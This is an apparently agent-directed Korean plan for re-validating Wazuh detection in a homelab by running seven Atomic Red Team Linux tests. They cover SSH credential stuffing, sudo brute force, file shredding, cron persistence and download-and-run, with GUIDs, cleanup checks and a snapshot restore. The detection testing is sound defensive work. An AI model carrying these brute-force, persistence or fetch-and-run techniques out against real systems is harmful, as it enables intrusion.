# Atomic Red Team Linux 재검증 실행 계획

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** target-web에서 Atomic 테스트 7건(변형 포함 9회)을 공식 절차로 실행하고, Wazuh 경보 여부를 예측과 나란히 기록해 탐지 문서를 갱신한다.

**Architecture:** 노트북(관리PC) → SSH(L3 허용) → target-web에서 `sudo pwsh` + Invoke-AtomicRedTeam 실행. 경보 확인은 Wazuh 서버 `alerts.json` 또는 대시보드 검색. 끝나면 target-web을 스냅샷으로 복원.

**Tech Stack:** Ubuntu 22.04.5, PowerShell 7(pwsh), Invoke-AtomicRedTeam, Wazuh 4.14.11, OPNsense 26.7, VirtualBox

**Spec:** `docs/superpowers/specs/2026-12-13-atomic-revalidation-design.md`

## Global Constraints

- 테스트는 한 번에 하나. 각 테스트 뒤 대기 후 경보 확인, 그다음 `-Cleanup`
- **예측은 실행 전에** 결과 문서에 적는다. 실행 뒤 예측 칸은 고치지 않는다
- 미탐이어도 수집 설정·룰은 바꾸지 않는다(설계 2절 비목표)
- 커밋·푸시는 사용자가 한다. Claude는 파일 준비까지
- 공개 레포에는 실행 기록·명령·경보 요약만. 내려받은 스크립트 원본은 넣지 않는다
- 켜는 VM은 OPNsense·wazuh-server·target-web 3대뿐(호스트 다운 이력)

## Review Focus

- `sudo` 비밀번호를 Claude가 모른다 → 비밀번호가 필요한 명령은 사용자가 입력. Task 1에서 `sudo -n true`로 확인하고 진행 방식을 정한다
- 시각 기준 불일치(VM UTC vs 대시보드 KST) → 결과 표는 UTC로 통일하고 대시보드 값은 변환해 적는다
- 정리 누락(`art` 사용자, `/etc/cron.d/persistevil`, root crontab, `/var/www/html/atomic-*`) → 각 Task 마지막에 존재하지 않음을 명령으로 확인
- 경보가 늦게 오는 경우(FIM 주기 검사) → "실행 후 N분 내 없음"으로 적고, 주기 검사 시각을 확인한 뒤 판정
- Atomic 원본이 바뀌는 경우 → atomics 커밋 해시와 테스트 GUID를 기록

---

## 테스트 공통 절차 (Task 3~9가 따른다)

1. `Invoke-AtomicTest <기법> -TestGuids <GUID> -ShowDetails [-InputArgs ...]` → 실제 실행될 명령을 결과 문서 "실행 명령" 칸에 그대로 옮긴다
2. 결과 문서 "예측" 칸 작성(경보 룰·근거 한 줄)
3. `-CheckPrereqs` → 없으면 `-GetPrereqs`
4. 실행 직전 UTC 시각 기록 → 실행
5. 2분 대기 → Task 1에서 정한 방식으로 경보 조회(`agent.name:target-web`, 실행 시각 −1분~+3분)
6. `-Cleanup` → 정리 확인 명령 실행
7. 결과 문서에 실제 경보(룰 ID·레벨·설명·시각)와 판정(탐지/미탐/부분), 미탐 원인(수집 안 함 / 룰 없음 / 주기 검사) 기록

---

### Task 1: 환경 확인과 스냅샷

**Files:**
- Create: `detections/atomic-revalidation-2026-12.md` (결과 표 뼈대: # · 기법 · 테스트(GUID) · 변형 · 실행 명령 · 예측 · 실행 시각(UTC) · 실제 경보 · 판정 · 미탐 원인)

**Interfaces:**
- Produces: 경보 조회 방식(A: 서버 `alerts.json` / B: 대시보드), 실행 방식(Claude SSH / 사용자 터미널), 에이전트 수집 현황 3줄

- [ ] VM 3대 기동 → 노트북에서 `ssh -i ~/.ssh/homelab_ed25519 dongwoo@10.10.10.20 hostname` = `target-web`
- [ ] target-web `sudo -n true` 결과 기록 → 실패면 실행은 사용자 터미널, Claude는 명령 제공·결과 판독
- [ ] target-web `/var/ossec/etc/ossec.conf`에서 `auth.log`·`syslog`·`journald` localfile 유무, syscheck `frequency`·`/etc` 감시 여부 기록 (읽기 권한 없으면 사용자가 `sudo grep` 실행)
- [ ] wazuh-server 접속 가능 여부와 `alerts.json` 조회 가능 여부 확인 → 조회 방식 A/B 결정
- [ ] OPNsense 차단 → Wazuh 룰 100110 동작 확인: target-web에서 `curl -m 5 http://example.com:8080` → 3분 안에 100110 경보가 오는지
- [ ] target-web 스냅샷 `before-atomic` 생성 → `VBoxManage snapshot target-web list`에 표시
- [ ] 결과 문서 뼈대 작성, 위 확인 결과를 "환경" 절에 기록

### Task 2: pwsh와 Invoke-AtomicRedTeam 설치

**Files:**
- Modify: `detections/atomic-revalidation-2026-12.md` ("환경" 절에 버전 기록)

- [ ] Microsoft 공식 문서의 Ubuntu 22.04 절차로 pwsh 설치(설치 전 문서 확인) → `pwsh --version` 기록
- [ ] `sudo pwsh`에서 공식 설치 스크립트로 `Install-AtomicRedTeam -getAtomics` → 설치 경로 기록
- [ ] atomics 버전 기록: 설치 날짜 + GitHub `redcanaryco/atomic-red-team` master 커밋 해시(API 또는 웹에서 확인)
- [ ] 확인: `Invoke-AtomicTest T1070.004 -ShowDetailsBrief`가 Linux 테스트 목록을 출력

### Task 3: #1 T1110.004 SSH Credential Stuffing From Linux

- GUID `4f08197a-2a8a-472d-9589-cd2895ef22ad`, 기본값(`target_host=localhost`)
- [ ] 공통 절차 1~7
- [ ] 정리 확인: 이 테스트는 cleanup 없음 → `/tmp/credstuffuserpass.txt` 남음을 기록하고 수동 삭제

### Task 4: #2 T1110.001 SUDO Brute Force - Debian

- GUID `ba1bf0b6-f32b-4db0-b7cc-d78cacc76700`, 기본값
- [ ] 공통 절차 1~7
- [ ] 정리 확인: `id art` → "no such user"

### Task 5: #3 T1070.004 Delete a single file (2회)

- GUID `562d737f-2fc6-4b09-8c2a-7f8ff0828480`
- ① 기본값(`/tmp/victim-files/`) ② `-InputArgs @{ parent_folder = "/var/www/html/atomic-t1070/"; file_to_delete = "/var/www/html/atomic-t1070/T1070.004-test.txt" }`
- [ ] ①, ② 각각 공통 절차 1~7 (②는 파일 생성 경보도 함께 기록 — 삭제 경보와 구분)
- [ ] 정리 확인: `ls /tmp/victim-files /var/www/html/atomic-t1070` 둘 다 없음

### Task 6: #4 T1070.004 Overwrite and delete with shred

- GUID `039b4b10-2900-404b-b67f-4b6d49aa6499`, `-InputArgs @{ file_to_shred = "/var/www/html/atomic-shred.txt" }`
- [ ] 공통 절차 1~7 (생성·덮어쓰기·삭제 경보를 각각 구분)
- [ ] 정리 확인: `ls /var/www/html/atomic-shred.txt` 없음

### Task 7: #5 T1053.003 Add script to /etc/cron.d

- GUID `078e69eb-d9fb-450e-b9d0-2e118217c846`, 기본값
- [ ] 공통 절차 1~5
- [ ] 2분 안에 경보 없으면: Task 1에서 기록한 syscheck 주기를 근거로 "주기 검사 대기"로 적고, **정리 전에** 사용자 승인 하에 `agent_control -r -u <id>`(서버, 즉시 검사)로 한 번 더 확인 — 실행 여부와 결과를 따로 표기
- [ ] 공통 절차 6~7. 정리 확인: `ls /etc/cron.d/persistevil` 없음

### Task 8: #6 T1053.003 Replace crontab with referenced file

- GUID `435057fb-74b1-410e-9403-d81baf194f75`, 기본값
- [ ] 실행 전 `sudo crontab -l` 원래 상태 기록
- [ ] 공통 절차 1~7
- [ ] 정리 확인: `sudo crontab -l`이 실행 전과 같음, `/tmp/persistevil`·`/tmp/notevil` 삭제

### Task 9: #7 T1105 Linux Download File and Run (2회)

- GUID `bdc373c5-e9cf-4563-8a7b-a9ba720a90f3`
- ① 기본값(GitHub raw, 443) ② `-InputArgs @{ remote_url = "http://example.com:8080/atomic.sh" }`
- [ ] ① 실행 전 내려받을 `atomic.sh` 내용을 GitHub에서 읽고 결과 문서에 요약(무엇을 하는 스크립트인지)
- [ ] ①, ② 각각 공통 절차 1~7. ②는 OPNsense 방화벽 로그(차단 `10.10.10.20 -> *:8080`)와 Wazuh 100110을 함께 기록
- [ ] 정리 확인: 실행 폴더에 `atomic.sh` 없음

### Task 10: 문서 갱신과 복원

**Files:**
- Modify: `detections/atomic-revalidation-2026-12.md` (요약·배운 점)
- Modify: `detections/T1110-ssh-bruteforce.md`, `detections/T1190-web-attack.md`, `detections/T1505.003-webshell-fim.md`
- Modify: `README.md`, `mitre-mapping.md`

- [ ] target-web의 실행 기록 CSV(`/tmp/Invoke-AtomicTest-ExecutionLog.csv`)를 노트북으로 복사 → 결과 표 시각과 대조(불일치 0)
- [ ] 결과 문서 요약 작성: 탐지 n / 미탐 n / 부분 n, 미탐 원인별 묶음
- [ ] 개별 탐지 문서 갱신(설계 7절 표대로), README 체크리스트, mitre-mapping
- [ ] 공개 전 점검: 문서에 디팽 안 된 외부 IP 없음(GitHub·example.com은 테스트 출처라 그대로), 비밀번호·키 없음
- [ ] target-web 종료 → `before-atomic` 복원 → 부팅 후 Wazuh 에이전트 Active 확인 → VM 3대 종료
- [ ] 사용자에게 커밋 대상 목록과 GitHub Desktop Summary 한 줄 전달
